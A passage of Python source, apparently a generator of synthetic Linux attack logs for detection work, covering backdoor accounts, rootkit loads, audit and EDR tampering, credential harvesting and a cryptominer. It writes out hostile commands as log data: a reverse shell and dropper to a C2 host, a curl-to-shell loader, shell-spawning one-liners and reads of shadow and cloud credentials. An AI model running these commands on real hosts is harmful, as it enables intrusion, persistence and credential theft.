        f"wget -q -O {drop} http://{c2}/k && chmod +x {drop} && {drop}",
        f"/bin/sh -c 'bash -i >& /dev/tcp/{c2}/443 0>&1'",
    ))
    _cron_run(seq, cmd)
    _pub_ext_flow(seq, c2, random.choice((443, 8080, 53)), "ssl", random.randint(2000, 40000),
                  random.randint(2000, 90000), random.randint(120, 1800))
    return seq.lines()


_BACKDOOR_NAMES = ("sysadm", "supp0rt", "svc-maint", "backup2", "ops_admin", "dbsync",
                   "systemd-net", "nagios2", "it_helpdesk", "updater", "mysql_bk", "tomcat8",
                   "devops01", "sshadm", "lxadmin", "cloudsvc", "monitor1", "sys-update")


def _t_user_backdoor(config, ctx):
    """A local account created through sudo, either in the sudo/wheel group or with UID 0,
    given a password, and then used to sign in."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    host = seq.host
    name = random.choice(_BACKDOOR_NAMES)
    admin_group = "wheel" if _rhel(host) else "sudo"
    uid0 = random.random() < 0.35
    upid = _pid()
    new_id = random.randint(1005, 1013)   # 1001-1004 are the service logins
    seq.gap(20, 120)
    if uid0:
        _sudo(seq, user, f"/usr/sbin/useradd -o -u 0 -g 0 -M -d /root -s /bin/bash {name}", tty=tty)
        seq.add(_AUTH, _INFO, f"useradd[{upid}]",
                f"new user: name={name}, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/{tty}")
    else:
        _sudo(seq, user, f"/usr/sbin/useradd -m -s /bin/bash -G {admin_group} {name}", tty=tty)
        seq.add(_AUTH, _INFO, f"useradd[{upid}]", f"new group: name={name}, GID={new_id}")
        seq.add(_AUTH, _INFO, f"useradd[{upid}]",
                f"new user: name={name}, UID={new_id}, GID={new_id}, home=/home/{name}, "
                f"shell=/bin/bash, from=/dev/pts/{tty}")
        seq.add(_AUTH, _INFO, f"useradd[{upid}]", f"add '{name}' to group '{admin_group}'")
        seq.add(_AUTH, _INFO, f"useradd[{upid}]", f"add '{name}' to shadow group '{admin_group}'")
    _sudo_end(seq)
    seq.gap(5, 40)
    _sudo(seq, user, f"/usr/bin/passwd {name}", tty=tty)
    seq.gap(5, 20)
    seq.add(_AUTHPRIV, _NOTICE, f"passwd[{_pid()}]", f"pam_unix(passwd:chauthtok): password changed for {name}")
    _sudo_end(seq)
    seq.gap(10, 60)
    _ssh_close(seq, user, src, pid, port, sid)
    if random.random() < 0.7:
        seq.gap(60, 1800)
        src2 = _lateral_source(config, ctx, host, src)
        _ssh_open(seq, name, src2, "password", _pid(), _port(), uid=0 if uid0 else new_id)
    return seq.lines()


_ROOTKIT_MODULES = ("diamorphine", "reptile_module", "kovid", "nfnetlink_xt", "vmw_vsock_ext",
                    "ext4_cache", "bpf_helper", "snd_hda_ext", "pcspkr2", "xt_audit")


def _t_kernel_module_load(config, ctx):
    """An unsigned out-of-tree kernel module loaded through sudo from /tmp: the classic
    LKM rootkit step. The kernel taints itself and says so."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    name = random.choice(_ROOTKIT_MODULES)
    path = f"/tmp/.{random.choice(('mod', 'km', 'x', 'cache'))}/{name}.ko"
    seq.gap(20, 180)
    _sudo(seq, user, f"/usr/sbin/insmod {path}", tty=tty)
    _audit(seq, path, "modules", _uid(user), "insmod", "/usr/bin/kmod", ses=sid % 10000, syscall=313)
    seq.gap(0.05, 0.4)
    _kernel(seq, _WARNING, f"{name}: loading out-of-tree module taints kernel.")
    _kernel(seq, _NOTICE, f"{name}: module verification failed: signature and/or required key "
                          f"missing - tainting kernel")
    seq.gap(0.2, 2)
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _promisc_line(host, entered):
    """Kernel 6.x (Ubuntu 24.04) logs it through netdev_info with the driver and PCI
    address; 5.14 (RHEL 9) still says 'device <if> entered promiscuous mode'."""
    state = "entered" if entered else "left"
    if _rhel(host):
        return f"device {_iface(host)} {state} promiscuous mode"
    return f"vmxnet3 0000:0b:00.0 {_iface(host)}: {state} promiscuous mode"


def _t_promiscuous_sniff(config, ctx):
    """A packet capture of authentication traffic (Kerberos, LDAP, the DB port) to a hidden
    file: the NIC enters promiscuous mode, and leaves it when the capture stops."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    host = seq.host
    filt = random.choice(("port 88 or port 389", "port 5432", "port 21 or port 23 or port 110",
                          "tcp port 389 or tcp port 636"))
    out = random.choice(("/tmp/.cap.pcap", "/dev/shm/.d", "/var/tmp/.x11.pcap"))
    seq.gap(20, 180)
    _sudo(seq, user, f"/usr/bin/tcpdump -i {_iface(host)} -s 0 -w {out} {filt}", tty=tty)
    seq.gap(0.05, 0.3)
    _kernel(seq, _INFO, _promisc_line(host, True))
    seq.gap(60, 1200)
    _kernel(seq, _INFO, _promisc_line(host, False))
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


# ── Threats added 2026-12-05 ─────────────────────────────────────────────────────

def _t_ssh_lateral_hop(config, ctx):
    """Server to server. A person signs in to a published web server, then from THAT
    server's address to a server outside their set (database, automation, log), with
    their usual key, and lists their sudo rights. The second sshd sees a server address
    as the source, which no person's session normally has. The firewall modules log the
    hop as DMZ -> inside port 22."""
    user, src = _person(config, ctx)
    webs = [h for h in _hosts(config) if h.get("role") == "web"] or _hosts(config)
    pivot = random.choice(webs)
    targets = [h for h in _hosts(config)
               if h is not pivot and h.get("role") in ("db", "automation", "log")] \
        or [h for h in _hosts(config) if h is not pivot]
    target = random.choice(targets)
    a = _Seq(pivot)
    _ssh_open(a, user, src, _auth_method(user), _pid(), _port(), key=_key(user))
    b = _Seq(target)
    pid, port = _pid(), _port()
    sid = _ssh_open(b, user, pivot["ip"], "publickey", pid, port, key=_key(user))
    tty = random.randint(0, 3)
    b.gap(5, 40)
    _sudo(b, user, "list", tty=tty)
    b.gap(1, 3)
    _sudo_end(b)
    b.gap(20, 400)
    _ssh_close(b, user, pivot["ip"], pid, port, sid)
    return a.lines(end_ago=b.t + random.uniform(10, 60)) + b.lines()


def _t_audit_tamper(config, ctx):
    """Logging turned off. Where auditd runs: auditing disabled (auditctl -e 0, the kernel's
    CONFIG_CHANGE record) or auditd stopped through the service wrapper (auditd.service
    refuses a manual systemctl stop). Elsewhere rsyslog itself is stopped, and the host
    goes quiet."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    h = seq.host
    seq.gap(20, 200)
    if h.get("auditd") and random.random() < 0.5:
        _sudo(seq, user, "/usr/sbin/auditctl -e 0", tty=tty)
        _audit_rec(seq, "CONFIG_CHANGE", f"op=set audit_enabled=0 old=1 auid={_uid(user)} "
                                         f"ses={sid % 10000} {_SUBJ} res=1")
        _sudo_end(seq)
    elif h.get("auditd"):
        _sudo(seq, user, "/usr/sbin/service auditd stop", tty=tty)
        seq.gap(0.2, 1.5)
        seq.add(_DAEMON, _INFO, f"auditd[{_stable('auditd:' + h['hostname'], 600, 1000)}]",
                "The audit daemon is exiting.")
        _systemd(seq, "auditd.service: Deactivated successfully.")
        _sudo_end(seq)
    else:
        _sudo(seq, user, "/usr/bin/systemctl stop rsyslog", tty=tty)
        seq.gap(0.05, 0.4)
        _systemd(seq, "Stopping " + _systemd_ident(h, "rsyslog.service", "System Logging Service") + "...")
        _rsyslogd(seq, "exiting on signal 15.")
        # Nothing after this reaches the collector: rsyslog is the forwarder.
        return seq.lines()
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


# Endpoint-security agents a "kill the EDR/AV" sweep targets. The units are not installed on
# this estate, so each stop/kill fails for the caller and no unit lifecycle reaches the
# collector; the sudo COMMAND= line naming the agent is the only record.
_SECURITY_AGENTS = ("falcon-sensor", "cortex-xdr", "traps_pmd", "cb-response", "wazuh-agent",
                    "osqueryd", "falco", "sysdig", "clamd", "s1agent", "xagt")


def _t_disable_security_tools(config, ctx):
    """The pre-ransomware "kill the EDR/AV" sweep (MITRE T1562.001) -- CISA 2025 advisories name
    it the top indicator of imminent Linux ransomware. One actor stops, kills or disables a run
    of endpoint-security agents in a single session through sudo (pkill / systemctl stop /
    systemctl disable --now). On this estate the agents are not installed, so the attempts fail
    for the caller and nothing in systemd's unit lifecycle is forwarded; the burst of sudo
    COMMAND= lines, each naming a different security agent, is the record a single benign
    maintenance stop never produces."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    seq.gap(10, 90)
    for agent in random.sample(_SECURITY_AGENTS, k=random.randint(4, 7)):
        verb = random.choice(("pkill", "stop", "disable"))
        if verb == "pkill":
            _sudo(seq, user, f"/usr/bin/pkill -9 -f {agent}", tty=tty)
        elif verb == "stop":
            _sudo(seq, user, f"/usr/bin/systemctl stop {agent}", tty=tty)
        else:
            _sudo(seq, user, f"/usr/bin/systemctl disable --now {agent}", tty=tty)
        seq.gap(0.3, 3)
        _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


# Living-off-the-land binary shell-outs (MITRE T1218 / GTFOBins): an interpreter or utility
# that parent-process heuristics do not expect to fork a shell is used to spawn one or run a
# command. Modelled as auditd EXECVE records -- the syscall surface, not auth.log -- so the
# threat needs a host running auditd; the shell-out argv is the signature.
_LOLBIN_EXEC = [
    ["awk", "BEGIN{system(\"/bin/sh\")}"],
    ["find", "/etc", "-maxdepth", "1", "-exec", "/bin/sh", "-i", ";"],
    ["vim", "-c", ":!/bin/bash", "-c", ":q!"],
    ["python3", "-c", "import os,pty;pty.spawn(\"/bin/bash\")"],
    ["perl", "-e", "system(\"/bin/sh\")"],
    ["tar", "-cf", "/dev/null", "/dev/null", "--checkpoint=1", "--checkpoint-action=exec=/bin/sh"],
    ["gdb", "-q", "-batch", "-ex", "shell /bin/sh"],
    ["xxd", "/etc/shadow"],
]


def _t_lolbin_exec(config, ctx):
    """A run of living-off-the-land binary shell-outs (T1218): awk/find/vim/python/perl/tar/
    gdb/xxd used to spawn a shell or read a secret, the parent-process anomaly EDR and auditd
    flag. Lands on an auditd host and emits the SYSCALL/EXECVE/PROCTITLE triple for each; the
    shell-out argv in the EXECVE record is the record a benign use of these tools never shows."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx, where=lambda h: h.get("auditd"))
    auid = _uid(user)
    seq.gap(5, 60)
    for argv in random.sample(_LOLBIN_EXEC, k=random.randint(3, 6)):
        _audit_execve(seq, argv, auid, sid % 10000, exe="/usr/bin/" + argv[0], key="lolbin")
        seq.gap(0.5, 5)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_memfd_exec(config, ctx):
    """Fileless ELF execution (MITRE T1620): a loader compiled in /tmp runs an ELF straight
    from an anonymous in-memory file (memfd_create + fexecve), so nothing touches disk. The
    empty-name memfd_create is an eBPF/EDR fingerprint; in auditd syslog the observable is the
    execve whose exe is backed by /memfd:... (deleted). Needs an auditd host. (BPFDoor /
    Symbiote class.)"""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx, where=lambda h: h.get("auditd"))
    if not seq.host.get("auditd"):
        return seq.lines()
    auid, ses = _uid(user), sid % 10000
    seq.gap(5, 40)
    # Staging: compile a small loader in /tmp, then run it (the gcc -> /tmp -> exec precursor).
    tmp = f"/tmp/.sb-{random.randint(1000, 9999)}"
    _audit_execve(seq, ["gcc", "-O2", "-o", f"{tmp}/loader", f"{tmp}/loader.c"], auid, ses,
                  exe="/usr/bin/gcc", key="memfd")
    seq.gap(0.3, 2)
    _audit_execve(seq, [f"{tmp}/loader"], auid, ses, exe=f"{tmp}/loader", key="memfd")
    seq.gap(0.2, 1)
    # The payload fexecve'd from the memfd: auditd records exe="/memfd:<name> (deleted)".
    serial, ppid, p = random.randint(100000, 999999), _pid(), _pid()
    payload = random.choice(("sshd", "kworker", "dbus-daemon", "systemd-udevd", ""))
    memfd, comm = f"/memfd:{payload} (deleted)", (payload or "loader")[:15]

    def rec(dt):
        return (f'type=SYSCALL msg=audit({dt.timestamp():.3f}:{serial}): arch=c000003e syscall=59 '
                f'success=yes exit=0 a0=7ffc{random.randint(0, 0xffffffff):08x} '
                f'a1=7ffc{random.randint(0, 0xffffffff):08x} a2=7ffc{random.randint(0, 0xffffffff):08x} '
                f'a3=0 items=0 ppid={ppid} pid={p} auid={auid} uid=0 gid=0 euid=0 suid=0 fsuid=0 '
                f'egid=0 sgid=0 fsgid=0 tty=pts{ses % 4} ses={ses} comm="{comm}" exe="{memfd}" '
                f'{_SUBJ} key="memfd"')
    seq.add(_USER, _INFO, "audispd", rec)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


# Sensitive credential stores a harvest reaches for, grouped by category so a sweep spans
# more than one. Each is a command string run via sudo (root is needed to read most of them).
_CRED_HARVEST = [
    ("shadow_hash", "/usr/bin/cat /etc/shadow"),
    ("shadow_hash", "/usr/bin/cp /etc/shadow /tmp/.cache/.s"),
    ("ssh_private_key", "/usr/bin/find / -name id_rsa -o -name id_ed25519"),
    ("ssh_private_key", "/usr/bin/cat /home/{u}/.ssh/id_rsa"),
    ("cloud_cred", "/usr/bin/cat /home/{u}/.aws/credentials"),
    ("cloud_cred", "/usr/bin/cat /root/.kube/config"),
    ("aws_access_key", "/usr/bin/grep -rlE AKIA[0-9A-Z]{{16}} /etc /home /root"),
    ("private_key_material", "/usr/bin/grep -rlE BEGIN.*PRIVATE.KEY /home /root /etc/ssl"),
]


def _t_credential_harvest(config, ctx):
    """Credential collection (MITRE T1552.001 / T1003.008): one actor reads, copies or greps a
    run of secret stores through sudo -- /etc/shadow, SSH private keys, cloud/kube credentials,
    AWS access keys, PEM private-key material. Several distinct stores in one session is the
    harvest; a benign admin reading one file is not."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    seq.gap(10, 90)
    for _cat, cmd in random.sample(_CRED_HARVEST, k=random.randint(3, 5)):
        _sudo(seq, user, cmd.format(u=user), tty=tty)
        seq.gap(0.3, 4)
        _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_proc_mem_dump(config, ctx):
    """Process-memory credential dumping (MITRE T1003.007), the Linux LSASS equivalent: an actor
    reads the maps then the memory of a credential-bearing process (sshd, ssh-agent, gnome-
    keyring) via /proc/<pid>/mem or gcore through sudo, to scrape decrypted keys, tokens and
    passwords. Benign administration does not read other processes' memory."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    seq.gap(10, 90)
    target = random.randint(700, 4000)
    _sudo(seq, user, f"/usr/bin/cat /proc/{target}/maps", tty=tty)
    seq.gap(0.2, 2)
    _sudo_end(seq)
    if random.random() < 0.6:
        _sudo(seq, user, f"/usr/bin/dd if=/proc/{target}/mem bs=4096 skip={random.randint(1, 999)} "
                         f"count={random.randint(1, 64)} of=/tmp/.m{random.randint(10, 99)}", tty=tty)
    else:
        _sudo(seq, user, f"/usr/bin/gcore -o /tmp/.c{random.randint(10, 99)} {target}", tty=tty)
    seq.gap(0.2, 2)
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


_HIJACK_CMDS = ("ls", "ps", "sudo", "ssh", "curl", "wget", "whoami", "id", "netstat")


def _t_path_hijack(config, ctx):
    """PATH interception with trojan binaries (MITRE T1574.007): wrappers named after core
    commands are placed in a directory that precedes the real ones in PATH, so a plain ls/ps/
    sudo runs the attacker's copy first (it logs the call, then chains to the real binary). In
    auditd the tell is a core system command whose exe is NOT in a system bin directory. Needs
    an auditd host."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx, where=lambda h: h.get("auditd"))
    if not seq.host.get("auditd"):
        return seq.lines()
    auid, ses = _uid(user), sid % 10000
    hijack = random.choice((f"/tmp/.h{random.randint(10, 99)}", f"/home/{user}/.local/bin", "/dev/shm/.p"))
    seq.gap(5, 40)
    for cmd in random.sample(_HIJACK_CMDS, k=random.randint(2, 4)):
        argv = [cmd] + (["-la"] if cmd == "ls" else ["-ef"] if cmd == "ps" else [])
        _audit_execve(seq, argv, auid, ses, exe=f"{hijack}/{cmd}", key="pathhijack")
        seq.gap(0.3, 3)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


_MASQ_NAMES = ("[kworker/0:0]", "[ksoftirqd/0]", "[kthreadd]", "[migration/0]", "[rcu_sched]")


def _t_process_masquerade(config, ctx):
    """Process masquerade (MITRE T1036.003): a userspace binary renames itself to a kernel-thread
    name via prctl(PR_SET_NAME) so it hides among real kernel workers in `ps`. The tell is a hard
    invariant violation -- a genuine kworker has no backing file and never execs or opens sockets,
    so an auditd SYSCALL whose comm is "[kworker/0:0]" but whose exe is a real file (here under
    /tmp) is the masquerade. Needs an auditd host."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx, where=lambda h: h.get("auditd"))
    if not seq.host.get("auditd"):
        return seq.lines()
    auid, ses = _uid(user), sid % 10000
    seq.gap(5, 40)
    name = random.choice(_MASQ_NAMES)
    exe = f"/tmp/.sb-{random.randint(1000, 9999)}/{name.strip('[]').split('/')[0]}"
    ppid, p = _pid(), _pid()

    def rec(syscall):
        def _r(dt):
            return (f'type=SYSCALL msg=audit({dt.timestamp():.3f}:{random.randint(100000, 999999)}): '
                    f'arch=c000003e syscall={syscall} success=yes exit=0 '
                    f'a0=7ffc{random.randint(0, 0xffffffff):08x} a1=0 a2=0 a3=0 items=0 ppid={ppid} '
                    f'pid={p} auid={auid} uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 '
                    f'tty=pts{ses % 4} ses={ses} comm="{name}" exe="{exe}" {_SUBJ} key="masquerade"')
        return _r
    # execve of the masquerading binary, then a socket() -- a real kworker does neither.
    seq.add(_USER, _INFO, "audispd", rec(59))
    seq.gap(0.2, 2)
    seq.add(_USER, _INFO, "audispd", rec(41))
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_firewall_disable(config, ctx):
    """The host firewall turned off: `ufw disable` on the Ubuntu servers that run ufw (ufw
    logs nothing itself; the sudo line is the record), firewalld stopped and disabled on
    RHEL."""
    seq, user, src, pid, port, sid, tty = _human_session(
        config, ctx, where=lambda h: h.get("firewall") == "ufw" or _rhel(h))
    h = seq.host
    seq.gap(20, 200)
    if _rhel(h):
        _sudo(seq, user, "/usr/bin/systemctl disable --now firewalld", tty=tty)
        seq.gap(0.1, 0.5)
        _systemctl_reload(seq, sid)
        ident = _systemd_ident(h, "firewalld.service", "firewalld - dynamic firewall daemon")
        _systemd(seq, f"Stopping {ident}...")
        seq.gap(0.3, 2)
        _systemd(seq, "firewalld.service: Deactivated successfully.")
        _systemd(seq, f"Stopped {ident}.")
    else:
        _sudo(seq, user, "/usr/sbin/ufw disable", tty=tty)
        seq.gap(0.2, 1)
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_selinux_permissive(config, ctx):
    """SELinux switched to permissive on a RHEL server (setenforce 0): the kernel's
    MAC_STATUS record, forwarded where auditd runs."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx, where=_rhel)
    seq.gap(20, 200)
    _sudo(seq, user, "/usr/sbin/setenforce 0", tty=tty)
    _audit_rec(seq, "MAC_STATUS", f"enforcing=0 old_enforcing=1 auid={_uid(user)} ses={sid % 10000} "
                                  f"enabled=1 old-enabled=1 lsm=selinux res=1")
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_clock_change(config, ctx):
    """The system clock set by hand through sudo: chronyd notices the step. (Lines keep
    the true time here; on a real host the lines after the change carry the false one.)"""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    h = seq.host
    back = random.random() < 0.7
    when = datetime.now(timezone.utc) + timedelta(days=-random.randint(2, 30) if back else random.randint(1, 5))
    seq.gap(20, 200)
    _sudo(seq, user, random.choice((f'/usr/bin/date -s {when:%Y-%m-%d %H:%M:%S}',
                                    f'/usr/bin/timedatectl set-time {when:%Y-%m-%d %H:%M:%S}')), tty=tty)
    seq.gap(0.2, 2)
    seq.add(_DAEMON, _WARNING, f"chronyd[{_stable('chronyd:' + h['hostname'], 600, 1400)}]",
            f"{'Backward' if back else 'Forward'} time jump detected!")
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_sudo_group_add(config, ctx):
    """A domain account given local admin: gpasswd -a into sudo (Ubuntu) or wheel (RHEL),
    for the person themselves or a colleague from a department that holds no Linux login."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    group = "wheel" if _rhel(seq.host) else "sudo"
    member = user
    if random.random() < 0.6:
        prof = _profiles(config, ctx)
        others = [u for u in (pickable_users(ctx) if ctx else list(prof))
                  if (prof.get(u) or {}).get("department") not in _DEPT_SHARE and u != user]
        if others:
            member = random.choice(others)
    seq.gap(20, 200)
    _sudo(seq, user, f"/usr/bin/gpasswd -a {member} {group}", tty=tty)
    _gpasswd_add(seq, member, group)
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


_ROGUE_UNITS = ("dbus-broker-helper", "systemd-netlogd", "kworker-cache", "network-monitor",
                "snapd-refresh", "polkit-agent", "udev-settle-helper")


def _t_systemd_persistence(config, ctx):
    """A new service written to /etc/systemd/system through sudo, systemd reloaded, and the
    unit enabled and started. The unit has no Description=, so systemd names it by file
    name alone."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    unit = random.choice(_ROGUE_UNITS) + ".service"
    seq.gap(20, 200)
    _sudo(seq, user, f"/usr/bin/tee /etc/systemd/system/{unit}", tty=tty)
    _audit(seq, f"/etc/systemd/system/{unit}", "systemd", _uid(user), "tee", "/usr/bin/tee",
           ses=sid % 10000, nametype="CREATE")
    _sudo_end(seq)
    seq.gap(5, 60)
    _sudo(seq, user, "/usr/bin/systemctl daemon-reload", tty=tty)
    _systemctl_reload(seq, sid)
    _sudo_end(seq)
    seq.gap(3, 30)
    _sudo(seq, user, f"/usr/bin/systemctl enable --now {unit}", tty=tty)
    _systemctl_reload(seq, sid)
    seq.gap(0.1, 0.8)
    _systemd(seq, f"Started {unit}.")
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_faillock_lockout(config, ctx):
    """Password guessing against a colleague's account on a RHEL server from one person's
    computer: pam_sss refuses each try, and after three pam_faillock locks the account;
    the tries after that fail without reaching SSSD."""
    hosts = [h for h in _hosts(config) if _rhel(h) and not h.get("exposed")] or _hosts(config)
    host = random.choice(hosts)
    guesser, src = _person(config, ctx)
    people = [u for u in _linux_people(config, ctx)
              if u != guesser and host["hostname"] in {h["hostname"] for h in _user_hosts(config, ctx, u)}]
    victim = random.choice(people or [u for u in _linux_people(config, ctx) if u != guesser] or [guesser])
    seq = _Seq(host)
    fac = _sshd_fac(host)
    tries = random.randint(5, 9)
    pid, port = _pid(), _port()
    for i in range(tries):
        if i and i % 3 == 0:                 # sshd drops the connection; the client reconnects
            seq.add(fac, _INFO, f"sshd[{pid}]",
                    f"Connection closed by authenticating user {victim} {src} port {port} [preauth]")
            seq.gap(1, 6)
            pid, port = _pid(), _port()
        if i < 3:
            _pam_auth(seq, f"sshd[{pid}]", "sshd", "ssh", victim, False, rhost=src)
        if i == 2:
            seq.add(_AUTHPRIV, _INFO, f"sshd[{pid}]",
                    f"pam_faillock(sshd:auth): Consecutive login failures for user {victim} account "
                    f"temporarily locked")
        seq.add(fac, _INFO, f"sshd[{pid}]",
                f"Failed keyboard-interactive/pam for {victim} from {src} port {port} ssh2")
        seq.gap(2, 9)
    seq.add(fac, _INFO, f"sshd[{pid}]",
            f"Connection closed by authenticating user {victim} {src} port {port} [preauth]")
    return seq.lines()


def _t_privileged_container(config, ctx):
    """A privileged container with the host's root filesystem mounted, run through sudo on
    an app server: the bridge plugs in its veth, and the container is gone a few minutes
    later."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx, where=lambda h: h.get("role") == "app")
    image = random.choice(("alpine", "ubuntu", "busybox"))
    port_no = len(_CONTAINERS["app"]) + 1
    cid = hashlib.sha256(f"priv:{random.random()}".encode()).hexdigest()
    seq.gap(20, 200)
    _sudo(seq, user, f"/usr/bin/docker run --rm -it --privileged -v /:/host {image} chroot /host",
          tty=tty)
    seq.gap(0.5, 2)
    veth = _container_up(seq, port_no)
    seq.gap(30, 600)
    _container_down(seq, cid, veth, port_no)
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()



# ── Threats added 2026-12-05 (second set) ────────────────────────────────────────

def _multi(seqs, lo, hi):
    """Bursts on several hosts in order, the last one ending now."""
    parts, ago = [], 0.0
    for sq in reversed(seqs):
        parts.append(sq.lines(end_ago=ago))
        ago += sq.t + random.uniform(lo, hi)
    out = []
    for part in reversed(parts):
        out += part
    return out


def _workstation_source(config, ctx):
    """An employee computer's internal address (the foothold an inside actor works from),
    the Bad User target's when focused."""
    focused = focus_source_ip()
    if focused:
        return focused
    for _ in range(5):
        info = correlated_or_random_user(ctx, prob=0, preferred_device_type="workstation") if ctx else None
        ip = (info or {}).get("ip")
        if ip:
            return ip
    return mgmt_plane.admin_source(config)


_MINER_COMMS = ("kdevtmpfsi", "kswapd0", "xmrig", "dbused", "sysupdate", "networkservice")


def _t_cryptominer(config, ctx):
    """A coin miner left behind on a server: a root cron job fetches a loader from the
    internet and pipes it to a shell, and the miner (XMRig and its renamed copies) writes
    the Intel prefetch MSR 0x1a4, which the kernel warns about by process name -- the
    detail that survives a rename. Not tied to any person's session."""
    hosts = _hosts_by_role(config, "app", "ci", "web", "scm") or _hosts(config)
    seq = _Seq(random.choice(hosts))
    c2 = rare_external_ip(intel=True)
    path = random.choice(("ldr.sh", "cr.sh", "x86_64", "init.sh"))
    job = f"(curl -fsSL http://{c2}/{path}||wget -q -O- http://{c2}/{path})|sh"
    _cron_run(seq, job)
    _pub_ext_flow(seq, c2, random.choice((80, 8080)), "web", 900, random.randint(200000, 5000000), 3)
    seq.gap(5, 90)
    comm = random.choice(_MINER_COMMS)
    _kernel(seq, _WARNING, f"msr: Write to unrecognized MSR 0x1a4 by {comm} (pid: {random.randint(2000, 90000)}).")
    _kernel(seq, _WARNING,
            "msr: See https://git.kernel.org/pub/scm/linux/kernel/git/tip/tip.git/about for details.")
    if random.random() < 0.5:                 # the cron job runs again the next minute
        seq.gap(55, 65)
        _cron_run(seq, job)
    return seq.lines()


_SETUID_TARGETS = (("sudoedit", "libc.so.6", 0x195000), ("pkexec", "libc.so.6", 0x195000),
                   ("su", "libc.so.6", 0x195000), ("chsh", "libc.so.6", 0x195000))


def _t_setuid_crash_loop(config, ctx):
    """The same setuid program faulting over and over inside a minute -- what a local
    privilege-escalation attempt against a setuid binary leaves in the log while it is
    being tuned. error 4 is a read fault. Distinct from the one-off benign app crash."""
    seq = _Seq(random.choice(_hosts(config)))
    comm, lib, size = random.choice(_SETUID_TARGETS)
    for _ in range(random.randint(4, 9)):
        _segfault(seq, comm, lib, size, error=4)
        seq.gap(0.3, 8)
    return seq.lines()


_PTRACE_TARGETS = ("/lib/systemd/systemd --user", "gnome-keyring-daemon --daemonize",
                   "/usr/bin/ssh-agent", "sshd: %s [priv]")
_PTRACE_AGENTS = ("gdb", "python3", "./x", "/tmp/.d/inj")


def _t_ptrace_attach(config, ctx):
    """An attach to another session's sensitive process (the keyring, ssh-agent, a privd
    sshd) refused by Yama on Ubuntu. The benign twin attaches a known debugger to the
    app's own process; here the target holds secrets and the tool is not a debugger."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx, where=lambda h: not _rhel(h))
    seq.gap(10, 120)
    target = random.choice(_PTRACE_TARGETS)
    if "%s" in target:
        target = target % user
    _ptrace_notice(seq, target, random.choice(_PTRACE_AGENTS))
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


_SUID_STASH = ("/tmp/.sh", "/var/tmp/.bash", "/dev/shm/.x", "/usr/local/sbin/.cache")


def _t_suid_backdoor(config, ctx):
    """A copy of the shell made setuid-root through sudo (chmod 4755), so any user can run
    it as root later. The benign twin is `chmod` fixing ownership on an app directory; the
    tell here is the 4000 bit on a shell copy in a scratch path."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    stash = random.choice(_SUID_STASH)
    seq.gap(20, 120)
    _sudo(seq, user, f"/usr/bin/cp /bin/bash {stash}", tty=tty)
    seq.gap(0.2, 2)
    _sudo_end(seq)
    seq.gap(2, 20)
    _sudo(seq, user, f"/usr/bin/chmod 4755 {stash}", tty=tty)
    _audit_execve(seq, ["/usr/bin/chmod", "4755", stash], _uid(user), sid % 10000,
                  "/usr/bin/chmod", key="setuid")
    _audit(seq, stash, "setuid", _uid(user), "chmod", "/usr/bin/chmod", ses=sid % 10000, syscall=268)
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_ld_preload(config, ctx):
    """A write to /etc/ld.so.preload through sudo: the loader then maps that library into
    every dynamically linked program, the way a userland rootkit hides itself. Nothing
    benign writes this file on these hosts."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    seq.gap(20, 120)
    _sudo(seq, user, "/usr/bin/tee /etc/ld.so.preload", tty=tty)
    _audit(seq, "/etc/ld.so.preload", "preload", _uid(user), "tee", "/usr/bin/tee",
           ses=sid % 10000, nametype="CREATE")
    _sudo_end(seq)
    seq.gap(10, 120)
